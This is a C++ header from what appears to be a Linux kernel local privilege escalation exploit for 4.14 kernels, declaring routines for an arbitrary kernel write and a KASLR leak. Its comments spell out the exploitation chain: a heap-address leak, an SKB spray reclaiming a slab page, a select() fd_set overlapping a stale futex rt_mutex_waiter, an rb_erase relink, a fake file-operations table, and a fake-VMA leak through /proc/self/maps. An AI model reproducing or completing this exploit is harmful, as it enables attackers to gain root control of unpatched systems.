#ifndef LSPRIVILEGE_ROUTE_SELECT_STACK_WRITE_H
#define LSPRIVILEGE_ROUTE_SELECT_STACK_WRITE_H

#include <cstdint>
#include <sys/types.h>

#include "support/status.hpp"

namespace lsprivilege::session {
    struct ExploitSession;
}

namespace lsprivilege::route {
    struct SelectWriteResult final {
        uintptr_t page_base = 0;
        uintptr_t value = 0;
        uintptr_t fake_fops = 0;
    };

    /* Non-perf 4.14 arbitrary 8-byte write:
     *  1. KernelSnitch leaks the current mm_struct address and an SKB spray
     *     reclaims its order-3 slab page with controlled payload;
     *  2. a select() fd_set on the waiter thread overlaps the stale
     *     futex_wait_requeue_pi rt_mutex_waiter, and a concurrent
     *     sched_setattr() walks it into an rb_erase() left-only relink.
     *
     * If value_from_fops is true the written value is the fake fops table
     * address in the reclaimed page (include_fops fills that table from
     * image_base); otherwise fixed_value is written. */
    struct SelectLeakResult final {
        bool ok = false;
        uintptr_t image_base = 0;
        uintptr_t mm_hint = 0;
        pid_t helper_pid = -1;
    };

    /* Non-perf KASLR leak: a helper process uses the same write primitive to
     * redirect its own mm->mmap to a fake VMA, then /proc/self/maps leaks
     * mm->binfmt through the VMA header device field.  The helper parks with the
     * fake mmap until the caller clears mm->mmap and kills it after the write
     * channel is up; the caller's own mm remains untouched for later forks. */
    Status select_stack_leak_kaslr(session::ExploitSession &session,
                                   SelectLeakResult *result);

    Status select_stack_write(session::ExploitSession &session,
                              uintptr_t target, uintptr_t fixed_value,
                              bool value_from_fops, bool include_fops,
                              uintptr_t image_base, uintptr_t mm_hint,
                              SelectWriteResult *result);

    /* Close the reclaim socket pair holding the current page. Must only be
     * called after every file descriptor whose f_op points into that page has
     * been closed. */
    void select_stack_release_page();
} // namespace lsprivilege::route

#endif
